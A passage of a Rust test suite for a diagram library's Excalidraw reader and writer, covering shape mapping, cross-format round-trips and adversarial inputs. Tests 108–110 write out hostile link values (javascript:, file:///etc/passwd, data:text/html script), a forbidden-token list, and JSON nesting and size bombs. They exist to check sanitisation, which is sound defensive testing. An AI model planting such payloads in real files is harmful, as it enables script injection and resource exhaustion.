        if sh.style.fill != Some(Fill::Solid(Color::rgb(0xDB, 0xEA, 0xFE))) {
            return Err(format!("custom master fill drifted: {:?}", sh.style.fill));
        }
        if sh.connection_points.len() != 2 {
            return Err(format!("custom master connection points drifted: {}", sh.connection_points.len()));
        }
        if !sh.properties.iter().any(|p| p.name == "Owner" && p.value == "Platform") {
            return Err(format!("custom master property drifted: {:?}", sh.properties));
        }
        Ok(())
    });

    // 105. Excalidraw rich architecture (rectangles w/ roundness, diamond, ellipse,
    //      frame container + membership, bound text `containerId`, bound dashed arrows +
    //      arrowheads, freedraw, rotation, opacity, groupIds, safe `https://` link).
    r.run("excalidraw-rich-architecture-shapes-frames-bindings-freedraw", || {
        let src = r##"{
  "type": "excalidraw",
  "version": 2,
  "source": "https://excalidraw.com",
  "elements": [
    {
      "id": "frame1",
      "type": "frame",
      "x": -120,
      "y": -60,
      "width": 520,
      "height": 280,
      "angle": 0,
      "strokeColor": "#64748b",
      "backgroundColor": "#f8fafc",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "dashed",
      "opacity": 100,
      "groupIds": [],
      "frameId": null,
      "roundness": null,
      "isDeleted": false,
      "name": "Edge Cluster"
    },
    {
      "id": "r1",
      "type": "rectangle",
      "x": -80,
      "y": 0,
      "width": 160,
      "height": 80,
      "angle": 0.25,
      "strokeColor": "#1d4ed8",
      "backgroundColor": "#dbeafe",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "opacity": 90,
      "groupIds": ["grp-edge"],
      "frameId": "frame1",
      "roundness": { "type": 3 },
      "link": "https://atrium.example.org/ingress",
      "isDeleted": false
    },
    {
      "id": "t_r1",
      "type": "text",
      "x": -70,
      "y": 24,
      "width": 140,
      "height": 32,
      "angle": 0.25,
      "strokeColor": "#1e3a8a",
      "backgroundColor": "transparent",
      "fillStyle": "solid",
      "strokeWidth": 1,
      "strokeStyle": "solid",
      "opacity": 100,
      "groupIds": ["grp-edge"],
      "frameId": "frame1",
      "roundness": null,
      "text": "API Gateway",
      "fontSize": 18,
      "fontFamily": 2,
      "textAlign": "center",
      "verticalAlign": "middle",
      "containerId": "r1",
      "isDeleted": false
    },
    {
      "id": "d1",
      "type": "diamond",
      "x": 160,
      "y": 0,
      "width": 140,
      "height": 90,
      "angle": 0,
      "strokeColor": "#b45309",
      "backgroundColor": "#fef3c7",
      "fillStyle": "hachure",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "opacity": 100,
      "groupIds": ["grp-edge"],
      "frameId": null,
      "roundness": null,
      "isDeleted": false
    },
    {
      "id": "t_d1",
      "type": "text",
      "x": 180,
      "y": 30,
      "width": 100,
      "height": 30,
      "angle": 0,
      "strokeColor": "#78350f",
      "backgroundColor": "transparent",
      "text": "Auth?",
      "fontSize": 16,
      "fontFamily": 2,
      "textAlign": "center",
      "verticalAlign": "middle",
      "containerId": "d1",
      "isDeleted": false
    },
    {
      "id": "e1",
      "type": "ellipse",
      "x": 460,
      "y": 10,
      "width": 140,
      "height": 80,
      "angle": 0,
      "strokeColor": "#15803d",
      "backgroundColor": "#dcfce7",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "dotted",
      "opacity": 80,
      "groupIds": [],
      "frameId": null,
      "roundness": null,
      "link": "mailto:ops@atrium.example.org",
      "isDeleted": false
    },
    {
      "id": "t_e1",
      "type": "text",
      "x": 480,
      "y": 35,
      "width": 100,
      "height": 30,
      "angle": 0,
      "strokeColor": "#14532d",
      "text": "Primary DB",
      "fontSize": 16,
      "fontFamily": 3,
      "textAlign": "center",
      "verticalAlign": "middle",
      "containerId": "e1",
      "isDeleted": false
    },
    {
      "id": "t_note",
      "type": "text",
      "x": -80,
      "y": 240,
      "width": 220,
      "height": 30,
      "angle": 0,
      "strokeColor": "#475569",
      "text": "Standalone Note",
      "fontSize": 14,
      "fontFamily": 2,
      "textAlign": "left",
      "verticalAlign": "top",
      "containerId": null,
      "isDeleted": false
    },
    {
      "id": "fd1",
      "type": "freedraw",
      "x": 180,
      "y": 240,
      "width": 120,
      "height": 40,
      "angle": 0,
      "strokeColor": "#dc2626",
      "backgroundColor": "transparent",
      "strokeWidth": 3,
      "strokeStyle": "solid",
      "opacity": 100,
      "points": [[0, 0], [30, 18], [65, -8], [120, 22]],
      "isDeleted": false
    },
    {
      "id": "arr1",
      "type": "arrow",
      "x": 80,
      "y": 40,
      "width": 80,
      "height": 0,
      "angle": 0,
      "strokeColor": "#1e293b",
      "strokeWidth": 2,
      "strokeStyle": "dashed",
      "opacity": 100,
      "points": [[0, 0], [40, -10], [80, 0]],
      "startBinding": { "elementId": "r1", "focus": 0, "gap": 1 },
      "endBinding": { "elementId": "d1", "focus": 0, "gap": 1 },
      "startArrowhead": "dot",
      "endArrowhead": "triangle",
      "isDeleted": false
    },
    {
      "id": "t_arr1",
      "type": "text",
      "x": 95,
      "y": 15,
      "width": 50,
      "height": 20,
      "text": "JWT",
      "fontSize": 14,
      "containerId": "arr1",
      "isDeleted": false
    },
    {
      "id": "arr2",
      "type": "arrow",
      "x": 300,
      "y": 45,
      "width": 160,
      "height": 5,
      "angle": 0,
      "strokeColor": "#0f766e",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "points": [[0, 0], [160, 5]],
      "startBinding": { "elementId": "d1", "focus": 0, "gap": 1 },
      "endBinding": { "elementId": "e1", "focus": 0, "gap": 1 },
      "startArrowhead": null,
      "endArrowhead": "arrow",
      "isDeleted": false
    }
  ],
  "appState": { "viewBackgroundColor": "#ffffff" },
  "files": {}
}"##;
        let (doc, loaded) = excalidraw::read(src.as_bytes()).map_err(|e| format!("excalidraw::read: {e}"))?;
        assert_diagram_finite(&doc, "excalidraw-rich")?;
        if loaded.pages != 1 || doc.pages.len() != 1 {
            return Err(format!("expected 1 page, got {}", doc.pages.len()));
        }
        let page = &doc.pages[0];
        // Bound text elements (`t_r1`, `t_d1`, `t_e1`, `t_arr1`) attach directly to parents -> 8 shapes total:
        // frame1, r1, d1, e1, t_note, fd1, arr1, arr2.
        if page.shapes.len() != 8 {
            return Err(format!("expected 8 shapes (bound texts attached to parents), got {}", page.shapes.len()));
        }
        if page.connects.len() != 4 {
            return Err(format!("expected 4 glued connects (2 arrows × 2 endpoints), got {}", page.connects.len()));
        }
        assert_contains_labels(&doc, &["Edge Cluster", "API Gateway", "Auth?", "Primary DB", "Standalone Note", "JWT"], "excalidraw-rich")?;

        // Verify frame container has both explicit (`r1`) and spatially enclosed (`d1`) members!
        let frame = page
            .shapes
            .iter()
            .find(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .ok_or_else(|| "missing Excalidraw frame container".to_string())?;
        if frame.structure.members.len() != 2 {
            return Err(format!("expected 2 frame members (explicit + spatial), got {:?}", frame.structure.members));
        }

        // Verify rounded rectangle, rotation (negated to Visio Y-up CCW), opacity, groupIds, and safe https link.
        let r1 = page
            .shapes
            .iter()
            .find(|s| s.text.plain_string() == "API Gateway")
            .ok_or_else(|| "missing API Gateway shape".to_string())?;
        if (r1.xform.angle + 0.25).abs() > 1e-4 {
            return Err(format!("expected Visio angle -0.25, got {}", r1.xform.angle));
        }
        if r1.style.stroke.as_ref().map_or(0.0, |st| st.rounding_in) <= 0.01 {
            return Err("rounded Excalidraw rectangle lost rounding_in".into());
        }
        if (r1.style.opacity.unwrap_or(1.0) - 0.9).abs() > 0.02 {
            return Err(format!("expected opacity ~0.9, got {:?}", r1.style.opacity));
        }
        if !r1.hyperlinks.iter().any(|h| h.address == "https://atrium.example.org/ingress") {
            return Err(format!("missing safe https hyperlink on r1: {:?}", r1.hyperlinks));
        }
        if r1.cells.get("User.ExcalidrawGroupIds").and_then(|c| c.val.as_str()) != Some("grp-edge") {
            return Err("missing preserved groupIds cell on r1".into());
        }

        // Verify dashed arrow + arrowheads (`dot` -> 10, `triangle` -> 4).
        let arr1 = page
            .shapes
            .iter()
            .find(|s| s.is_1d && s.text.plain_string() == "JWT")
            .ok_or_else(|| "missing JWT arrow".to_string())?;
        let st = arr1.style.stroke.as_ref().ok_or_else(|| "missing arrow stroke".to_string())?;
        if st.dash != DashPattern::Dash || st.begin_arrow != 10 || st.end_arrow != 4 {
            return Err(format!("unexpected arrow style: dash={:?} begin={} end={}", st.dash, st.begin_arrow, st.end_arrow));
        }

        // Verify freedraw shape has multi-point vector path geometry.
        let fd = page
            .shapes
            .iter()
            .find(|s| s.cells.get("User.ExcalidrawType").and_then(|c| c.val.as_str()) == Some("freedraw"))
            .ok_or_else(|| "missing freedraw shape".to_string())?;
        if fd.geoms.first().map_or(0, |g| g.rows.len()) != 4 {
            return Err(format!("expected 4 geometry rows on freedraw, got {:?}", fd.geoms));
        }

        let items = draw_page(&doc, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items for rich Excalidraw diagram".into());
        }
        Ok(())
    });

    // 106. Excalidraw -> `.odiagram` -> `.excalidraw` -> `.odiagram` bidirectional round-trip!
    r.run("excalidraw-odiagram-excalidraw-odiagram-roundtrip", || {
        let src = r##"{
  "type": "excalidraw",
  "version": 2,
  "source": "atrium-test",
  "elements": [
    {
      "id": "f1",
      "type": "frame",
      "x": 20,
      "y": 20,
      "width": 440,
      "height": 220,
      "strokeColor": "#64748b",
      "backgroundColor": "#f1f5f9",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "opacity": 100,
      "name": "Service Mesh",
      "isDeleted": false
    },
    {
      "id": "a",
      "type": "rectangle",
      "x": 50,
      "y": 70,
      "width": 140,
      "height": 80,
      "angle": 0.15,
      "strokeColor": "#1d4ed8",
      "backgroundColor": "#dbeafe",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "opacity": 85,
      "roundness": { "type": 3 },
      "frameId": "f1",
      "groupIds": ["g1"],
      "link": "https://example.org/orders",
      "isDeleted": false
    },
    {
      "id": "a_t",
      "type": "text",
      "x": 60,
      "y": 95,
      "width": 120,
      "height": 30,
      "text": "Orders\nService",
      "fontSize": 16,
      "containerId": "a",
      "isDeleted": false
    },
    {
      "id": "b",
      "type": "diamond",
      "x": 270,
      "y": 70,
      "width": 150,
      "height": 90,
      "strokeColor": "#b45309",
      "backgroundColor": "#fef3c7",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "dashed",
      "opacity": 100,
      "frameId": "f1",
      "isDeleted": false
    },
    {
      "id": "b_t",
      "type": "text",
      "x": 295,
      "y": 100,
      "width": 100,
      "height": 30,
      "text": "Valid?",
      "fontSize": 16,
      "containerId": "b",
      "isDeleted": false
    },
    {
      "id": "c",
      "type": "ellipse",
      "x": 520,
      "y": 75,
      "width": 130,
      "height": 80,
      "strokeColor": "#15803d",
      "backgroundColor": "#dcfce7",
      "fillStyle": "solid",
      "strokeWidth": 2,
      "strokeStyle": "dotted",
      "opacity": 100,
      "isDeleted": false
    },
    {
      "id": "c_t",
      "type": "text",
      "x": 540,
      "y": 100,
      "width": 90,
      "height": 30,
      "text": "Ledger",
      "fontSize": 16,
      "containerId": "c",
      "isDeleted": false
    },
    {
      "id": "e1",
      "type": "arrow",
      "x": 190,
      "y": 110,
      "width": 80,
      "height": 0,
      "strokeColor": "#0f172a",
      "strokeWidth": 2,
      "strokeStyle": "dashed",
      "points": [[0, 0], [80, 0]],
      "startBinding": { "elementId": "a", "focus": 0, "gap": 1 },
      "endBinding": { "elementId": "b", "focus": 0, "gap": 1 },
      "startArrowhead": null,
      "endArrowhead": "triangle",
      "isDeleted": false
    },
    {
      "id": "e1_t",
      "type": "text",
      "x": 210,
      "y": 90,
      "width": 40,
      "height": 20,
      "text": "check",
      "fontSize": 14,
      "containerId": "e1",
      "isDeleted": false
    },
    {
      "id": "e2",
      "type": "arrow",
      "x": 420,
      "y": 115,
      "width": 100,
      "height": 0,
      "strokeColor": "#0f172a",
      "strokeWidth": 2,
      "strokeStyle": "solid",
      "points": [[0, 0], [100, 0]],
      "startBinding": { "elementId": "b", "focus": 0, "gap": 1 },
      "endBinding": { "elementId": "c", "focus": 0, "gap": 1 },
      "startArrowhead": "bar",
      "endArrowhead": "diamond",
      "isDeleted": false
    }
  ],
  "appState": { "viewBackgroundColor": "#f8fafc" },
  "files": {}
}"##;
        let (doc0, _) = excalidraw::read(src.as_bytes()).map_err(|e| format!("read 1: {e}"))?;
        let orig_shapes = doc0.pages[0].shapes.len();
        let orig_connects = doc0.pages[0].connects.len();

        let od1 = write_diagram(&doc0, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d1 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;

        let ex_bytes = excalidraw::write(&d1).map_err(|e| format!("excalidraw::write: {e}"))?;
        let ex_str = std::str::from_utf8(&ex_bytes).map_err(|e| e.to_string())?;
        if !ex_str.contains("\"type\": \"excalidraw\"") || !ex_str.contains("\"version\": 2") {
            return Err("exported Excalidraw missing v2 header".into());
        }
        if !ex_str.contains("\"type\":\"frame\"")
            || !ex_str.contains("\"type\":\"diamond\"")
            || !ex_str.contains("\"type\":\"ellipse\"")
        {
            return Err("exported Excalidraw missing expected shape types".into());
        }

        let (d2_doc, _) = excalidraw::read(&ex_bytes).map_err(|e| format!("read 2: {e}"))?;
        let od2 = write_diagram(&d2_doc, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d3 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d3, "excalidraw-rt")?;
        if d3.pages[0].shapes.len() != orig_shapes {
            return Err(format!("shape count drifted across Excalidraw round-trip: orig={orig_shapes} got={}", d3.pages[0].shapes.len()));
        }
        if d3.pages[0].connects.len() != orig_connects {
            return Err(format!("connects drifted across Excalidraw round-trip: orig={orig_connects} got={}", d3.pages[0].connects.len()));
        }
        assert_contains_labels(&d3, &["Service Mesh", "Orders\nService", "Valid?", "Ledger", "check"], "excalidraw-rt")?;
        let has_https = d3.pages[0]
            .shapes
            .iter()
            .any(|s| s.hyperlinks.iter().any(|h| h.address == "https://example.org/orders"));
        if !has_https {
            return Err("safe https link lost across Excalidraw round-trip".into());
        }
        let containers = d3.pages[0]
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .count();
        if containers != 1 {
            return Err(format!("expected 1 preserved frame container after Excalidraw round-trip, got {containers}"));
        }
        Ok(())
    });

    // 107. Excalidraw -> `.odiagram` -> `.vsdx` -> `.odiagram` cross-format round-trip!
    r.run("excalidraw-odiagram-vsdx-odiagram-cross-format-roundtrip", || {
        let src = r##"{
  "type": "excalidraw",
  "version": 2,
  "elements": [
    { "id": "fr", "type": "frame", "x": 0, "y": 0, "width": 420, "height": 180, "name": "Data Plane", "isDeleted": false },
    { "id": "n1", "type": "rectangle", "x": 30, "y": 50, "width": 140, "height": 70, "strokeColor": "#1d4ed8", "backgroundColor": "#dbeafe", "fillStyle": "solid", "roundness": { "type": 3 }, "frameId": "fr", "link": "https://example.org/ingest", "isDeleted": false },
    { "id": "t1", "type": "text", "x": 40, "y": 70, "width": 120, "height": 30, "text": "Ingest", "containerId": "n1", "isDeleted": false },
    { "id": "n2", "type": "ellipse", "x": 250, "y": 50, "width": 140, "height": 70, "strokeColor": "#15803d", "backgroundColor": "#dcfce7", "fillStyle": "solid", "frameId": "fr", "isDeleted": false },
    { "id": "t2", "type": "text", "x": 270, "y": 70, "width": 100, "height": 30, "text": "Store", "containerId": "n2", "isDeleted": false },
    { "id": "a1", "type": "arrow", "x": 170, "y": 85, "width": 80, "height": 0, "points": [[0, 0], [80, 0]], "startBinding": { "elementId": "n1", "focus": 0, "gap": 1 }, "endBinding": { "elementId": "n2", "focus": 0, "gap": 1 }, "endArrowhead": "triangle", "strokeStyle": "dashed", "isDeleted": false },
    { "id": "at1", "type": "text", "x": 190, "y": 65, "width": 40, "height": 20, "text": "WAL", "containerId": "a1", "isDeleted": false }
  ],
  "appState": { "viewBackgroundColor": "#ffffff" },
  "files": {}
}"##;
        let (doc, _) = excalidraw::read(src.as_bytes()).map_err(|e| format!("excalidraw::read: {e}"))?;
        let orig_shapes = doc.pages[0].shapes.len();
        let orig_connects = doc.pages[0].connects.len();

        let od1 = write_diagram(&doc, None).map_err(|e| format!("write .odiagram 1: {e}"))?;
        let d1 = read_diagram(&od1).map_err(|e| format!("read .odiagram 1: {e}"))?;

        let vsdx_bytes = vsdx::write(&d1, Vec::new()).map_err(|e| format!("vsdx::write: {e}"))?;
        let (d2_doc, _) = vsdx::read(&vsdx_bytes).map_err(|e| format!("vsdx::read: {e}"))?;

        let od2 = write_diagram(&d2_doc, None).map_err(|e| format!("write .odiagram 2: {e}"))?;
        let d3 = read_diagram(&od2).map_err(|e| format!("read .odiagram 2: {e}"))?;

        assert_diagram_finite(&d3, "excalidraw-vsdx-rt")?;
        if d3.pages[0].shapes.len() != orig_shapes {
            return Err(format!("shape count drifted across Excalidraw->odiagram->vsdx->odiagram: orig={orig_shapes} got={}", d3.pages[0].shapes.len()));
        }
        if d3.pages[0].connects.len() != orig_connects {
            return Err(format!("connects drifted across Excalidraw->odiagram->vsdx->odiagram: orig={orig_connects} got={}", d3.pages[0].connects.len()));
        }
        let containers = d3.pages[0]
            .shapes
            .iter()
            .filter(|s| matches!(s.structure.kind, StructureKind::Container { .. }))
            .count();
        if containers != 1 {
            return Err(format!("expected 1 preserved container after VSDX round-trip, got {containers}"));
        }
        assert_contains_labels(&d3, &["Data Plane", "Ingest", "Store", "WAL"], "excalidraw-vsdx-rt")?;
        let items = draw_page(&d3, 0, &StubFonts, &DrawOptions::default());
        if items.is_empty() {
            return Err("draw_page produced 0 items after Excalidraw->VSDX round-trip".into());
        }
        Ok(())
    });

    // 108. Excalidraw adversarial hostile links (`javascript:alert(1)`, `file:///etc/passwd`,
    //      `data:text/html`) -> path-free `Kind::Inert` note + zero URL leakage + `isDeleted: true` filtering.
    r.run("excalidraw-adversarial-hostile-links-zero-leak-and-deleted-filter", || {
        let src = r##"{
  "type": "excalidraw",
  "version": 2,
  "elements": [
    {
      "id": "bad1",
      "type": "rectangle",
      "x": 10,
      "y": 10,
      "width": 120,
      "height": 60,
      "link": "javascript:alert(1)",
      "isDeleted": false
    },
    {
      "id": "bad2",
      "type": "rectangle",
      "x": 160,
      "y": 10,
      "width": 120,
      "height": 60,
      "link": "file:///etc/passwd",
      "isDeleted": false
    },
    {
      "id": "bad3",
      "type": "rectangle",
      "x": 310,
      "y": 10,
      "width": 120,
      "height": 60,
      "link": "data:text/html,<script>evil()</script>",
      "isDeleted": false
    },
    {
      "id": "ok1",
      "type": "rectangle",
      "x": 460,
      "y": 10,
      "width": 120,
      "height": 60,
      "link": "https://safe.example.org/doc",
      "isDeleted": false
    },
    {
      "id": "ghost_box",
      "type": "rectangle",
      "x": 10,
      "y": 120,
      "width": 120,
      "height": 60,
      "isDeleted": true
    },
    {
      "id": "ghost_txt",
      "type": "text",
      "x": 20,
      "y": 135,
      "width": 100,
      "height": 20,
      "text": "GHOST_DELETED_SECRET",
      "containerId": "ghost_box",
      "isDeleted": true
    }
  ],
  "appState": { "viewBackgroundColor": "#ffffff" },
  "files": {}
}"##;
        let (doc, loaded) = excalidraw::read(src.as_bytes()).map_err(|e| format!("excalidraw::read: {e}"))?;
        assert_diagram_finite(&doc, "excalidraw-hostile-links")?;

        // Deleted elements must be completely filtered out -> only 4 live rectangles remain.
        if doc.pages[0].shapes.len() != 4 {
            return Err(format!("expected 4 live shapes after isDeleted filtering, got {}", doc.pages[0].shapes.len()));
        }

        // Report must record Kind::Inert notes and leak ZERO hostile URL bytes!
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("inert\t3\t")) {
            return Err(format!("expected 3 inert notes for hostile links, got {lines:?}"));
        }
        let forbidden = [
            "javascript:",
            "alert(1)",
            "file://",
            "/etc/passwd",
            "data:text/html",
            "evil()",
            "GHOST_DELETED_SECRET",
        ];
        for l in &lines {
            for tok in forbidden {
                if l.contains(tok) {
                    return Err(format!("Excalidraw report leaked '{tok}' in line: {l}"));
                }
            }
        }
        for sh in &doc.pages[0].shapes {
            let txt = sh.text.plain_string();
            for tok in forbidden {
                if sh.name.contains(tok) || txt.contains(tok) {
                    return Err(format!("Excalidraw shape leaked '{tok}'"));
                }
                for h in &sh.hyperlinks {
                    if h.address.contains(tok) {
                        return Err(format!("Excalidraw hyperlink leaked '{tok}'"));
                    }
                }
            }
        }
        let safe_count: usize = doc.pages[0].shapes.iter().map(|s| s.hyperlinks.len()).sum();
        if safe_count != 1 {
            return Err(format!("expected exactly 1 safe https hyperlink retained, got {safe_count}"));
        }

        // Verify writer also strips any disallowed hyperlinks if present in an unvalidated model.
        let mut dirty = doc.clone();
        dirty.pages[0].shapes[0].hyperlinks.push(Hyperlink {
            name: "Evil".into(),
            address: "javascript:alert(1)".into(),
            ..Default::default()
        });
        let exported = excalidraw::write(&dirty).map_err(|e| format!("excalidraw::write: {e}"))?;
        let exp_str = std::str::from_utf8(&exported).map_err(|e| e.to_string())?;
        if exp_str.contains("javascript:") || exp_str.contains("alert(1)") {
            return Err("excalidraw::write leaked hostile javascript: link".into());
        }

        // Verify padded oversized link (> MAX_HYPERLINK_BYTES with leading whitespace) is refused,
        // bound-text hostile link still triggers Kind::Inert when parent has a safe link, and
        // extreme finite floats in `excalidraw::write` never emit `inf`/`NaN`.
        let padded_over = format!("   https://over.example.org/{}", "a".repeat(4090));
        let edge_src = format!(
            "{{\"type\":\"excalidraw\",\"version\":2,\"elements\":[\
               {{\"id\":\"o1\",\"type\":\"rectangle\",\"x\":0,\"y\":0,\"width\":80,\"height\":40,\"link\":\"{padded_over}\"}},\
               {{\"id\":\"p1\",\"type\":\"rectangle\",\"x\":100,\"y\":0,\"width\":80,\"height\":40,\"link\":\"https://parent.example.org/ok\"}},\
               {{\"id\":\"t1\",\"type\":\"text\",\"x\":110,\"y\":10,\"width\":60,\"height\":20,\"text\":\"Bound\",\"containerId\":\"p1\",\"link\":\"javascript:alert(7)\"}}\
             ]}}"
        );
        let (edge_doc, edge_loaded) = excalidraw::read(edge_src.as_bytes()).map_err(|e| e.to_string())?;
        if !edge_doc.pages[0].shapes[0].hyperlinks.is_empty() {
            return Err("padded oversized Excalidraw link was silently truncated and accepted".into());
        }
        if edge_doc.pages[0].shapes[1].hyperlinks.first().map(|h| h.address.as_str())
            != Some("https://parent.example.org/ok")
        {
            return Err("parent safe link did not take precedence over bound text link".into());
        }
        let edge_lines = edge_loaded.report.lines();
        if !edge_lines.iter().any(|l| l.starts_with("inert\t2\t"))
            || edge_lines.iter().any(|l| l.contains("over.example.org") || l.contains("javascript:") || l.contains("alert(7)"))
        {
            return Err(format!("unexpected inert report for padded oversized + bound hostile link: {edge_lines:?}"));
        }

        let mut extreme = Diagram::new();
        let mut ep = Page::new(1, "Extreme");
        let mut es = Shape::new_rect(1, 1.0, 1.0, 1.0, 1.0);
        es.xform.pin_x = 1e303;
        es.xform.pin_y = -1e303;
        ep.add_shape(es);
        extreme.pages = vec![ep];
        let ext_bytes = excalidraw::write(&extreme).map_err(|e| format!("excalidraw::write extreme: {e}"))?;
        let ext_str = std::str::from_utf8(&ext_bytes).map_err(|e| e.to_string())?;
        if ext_str.contains("inf") || ext_str.contains("Inf") || ext_str.contains("NaN") {
            return Err("excalidraw::write emitted non-JSON inf/NaN for extreme finite float".into());
        }
        let (ext_rt, _) = excalidraw::read(&ext_bytes).map_err(|e| format!("excalidraw::read extreme rt: {e}"))?;
        assert_diagram_finite(&ext_rt, "excalidraw-extreme-rt")?;
        Ok(())
    });

    // 109. Excalidraw adversarial deep JSON nesting (`[[[[...`) & huge `elements`/`points`/byte bombs.
    r.run("excalidraw-adversarial-deep-nesting-and-elements-points-bombs", || {
        // 1. Bare deep bracket bomb `[[[[...`
        let bare_nest = format!("{}{}", "[".repeat(5_000), "]".repeat(5_000));
        if excalidraw::read(bare_nest.as_bytes()).is_ok() {
            return Err("bare deep JSON array bomb was accepted".into());
        }
        // 2. Deep nesting inside valid Excalidraw object (> MAX_JSON_DEPTH = 32)
        let depth_bomb = format!(
            "{{\"type\":\"excalidraw\",\"elements\":[],\"extra\":{}{}}}",
            "[".repeat(excalidraw::MAX_JSON_DEPTH + 4),
            "]".repeat(excalidraw::MAX_JSON_DEPTH + 4),
        );
        if excalidraw::read(depth_bomb.as_bytes()).is_ok() {
            return Err("> MAX_JSON_DEPTH Excalidraw nesting bomb was accepted".into());
        }
        // 3. Elements count bomb (> MAX_ELEMENTS = 4,000)
        let mut el_bomb = String::from("{\"type\":\"excalidraw\",\"elements\":[");
        for i in 0..=excalidraw::MAX_ELEMENTS {
            if i > 0 {
                el_bomb.push(',');
            }
            el_bomb.push_str("{\"id\":\"x\",\"type\":\"rectangle\",\"x\":0,\"y\":0,\"width\":10,\"height\":10}");
        }
        el_bomb.push_str("]}");
        if excalidraw::read(el_bomb.as_bytes()).is_ok() {
            return Err("> MAX_ELEMENTS Excalidraw bomb was accepted".into());
        }
        // 4. Points-per-element bomb (> MAX_POINTS_PER_ELEMENT = 2,048)
        let mut pt_bomb = String::from(
            "{\"type\":\"excalidraw\",\"elements\":[{\"id\":\"p\",\"type\":\"freedraw\",\"x\":0,\"y\":0,\"width\":10,\"height\":10,\"points\":[",
        );
        for i in 0..=excalidraw::MAX_POINTS_PER_ELEMENT {
            if i > 0 {
                pt_bomb.push(',');
            }
            pt_bomb.push_str("[1,2]");
        }
        pt_bomb.push_str("]}]}");
        if excalidraw::read(pt_bomb.as_bytes()).is_ok() {
            return Err("> MAX_POINTS_PER_ELEMENT Excalidraw bomb was accepted".into());
        }
        // 5. Oversized raw payload (> MAX_EXCALIDRAW_BYTES = 16 MiB)
        let huge = vec![b' '; excalidraw::MAX_EXCALIDRAW_BYTES + 1];
        if excalidraw::read(&huge).is_ok() {
            return Err("> MAX_EXCALIDRAW_BYTES payload was accepted".into());
        }
        // 6. Non-finite overflow number (1e500 -> Inf) and unquoted NaN/Infinity
        for bad in [
            r#"{"type":"excalidraw","elements":[{"id":"a","type":"rectangle","x":1e500,"y":0,"width":10,"height":10}]}"#,
            r#"{"type":"excalidraw","elements":[{"id":"a","type":"rectangle","x":NaN,"y":0,"width":10,"height":10}]}"#,
            r#"{"type":"excalidraw","elements":[{"id":"a","type":"rectangle","x":Infinity,"y":0,"width":10,"height":10}]}"#,
            r#"{"type":"excalidraw","elements":[{"id":"a","type":"rectangle","x":-Infinity,"y":0,"width":10,"height":10}]}"#,
        ] {
            if excalidraw::read(bad.as_bytes()).is_ok() {
                return Err(format!("non-finite Excalidraw number was accepted: {bad}"));
            }
        }
        Ok(())
    });

    // 110. Excalidraw adversarial UTF-8 & escaped lone-surrogate / control JSON strings
    //      (`"\uD800"`, `"\u0000"`, `"日本語"`, `"ééé"`), plus raw NUL/invalid UTF-8 rejection.
    r.run("excalidraw-adversarial-utf8-lone-surrogate-and-control-strings", || {
        let src = format!(
            "{{\"type\":\"excalidraw\",\"version\":2,\"elements\":[\
               {{\"id\":\"t1\",\"type\":\"text\",\"x\":10,\"y\":10,\"width\":200,\"height\":40,\
                 \"text\":\"Lone \\uD800 End \\uDFFF Null \\u0000 Ctrl \\u0007 Pair \\uD83D\\uDE80 日本語 ééé\"}},\
               {{\"id\":\"t2\",\"type\":\"text\",\"x\":10,\"y\":80,\"width\":200,\"height\":40,\
                 \"text\":\"{}\"}}\
             ]}}",
            "日本".repeat(1_600) // 9,600 bytes > MAX_TEXT_BYTES (8,192) on 3-byte UTF-8 boundary
        );
        let (doc, loaded) = excalidraw::read(src.as_bytes()).map_err(|e| format!("excalidraw::read: {e}"))?;
        assert_diagram_finite(&doc, "excalidraw-utf8")?;
        if doc.pages[0].shapes.len() != 2 {
            return Err(format!("expected 2 text shapes, got {}", doc.pages[0].shapes.len()));
        }
        let s0 = doc.pages[0].shapes[0].text.plain_string();
        if !s0.contains('\u{FFFD}') || !s0.contains("🚀") || !s0.contains("日本語") || !s0.contains("ééé") {
            return Err(format!("unexpected decoded UTF-8/surrogate text: {s0:?}"));
        }
        if s0.contains('\0') || s0.contains('\x07') {
            return Err(format!("escaped NUL/control leaked into ShapeText: {s0:?}"));
        }
        let s1 = doc.pages[0].shapes[1].text.plain_string();
        if s1.len() > excalidraw::MAX_TEXT_BYTES || s1.is_empty() {
            return Err(format!("oversized UTF-8 text not bounded cleanly: len={}", s1.len()));
        }
        let lines = loaded.report.lines();
        if !lines.iter().any(|l| l.starts_with("approximate\t")) {
            return Err(format!("expected approximate note for lone surrogate/control sanitization: {lines:?}"));
        }
        if !lines.iter().any(|l| l.starts_with("dropped\t")) {
            return Err(format!("expected dropped note for oversized text truncation: {lines:?}"));
        }
        // Raw NUL byte, raw control char, and invalid UTF-8 must be rejected cleanly.
        if excalidraw::read(b"{\"type\":\"excalidraw\"\x00,\"elements\":[]}").is_ok()
            || excalidraw::read(b"{\"type\":\"excalidraw\",\"elements\":[]}\x07").is_ok()
            || excalidraw::read(b"\xFF\xFE{\"type\":\"excalidraw\"}").is_ok()
        {
            return Err("raw NUL / control / invalid UTF-8 Excalidraw input was accepted".into());
        }
        // Re-exporting the sanitized diagram must emit clean valid Excalidraw JSON that re-reads cleanly.
        let rt_bytes = excalidraw::write(&doc).map_err(|e| format!("excalidraw::write: {e}"))?;
        let (rt_doc, _) = excalidraw::read(&rt_bytes).map_err(|e| format!("excalidraw::read rt: {e}"))?;
        assert_diagram_finite(&rt_doc, "excalidraw-utf8-rt")?;
        Ok(())
    });

    // 111. Excalidraw non-excalidraw JSON refusal (`{"type":"other"}`, missing type, array, trailing garbage).
    r.run("excalidraw-non-excalidraw-json-refusal", || {
        for bad in [
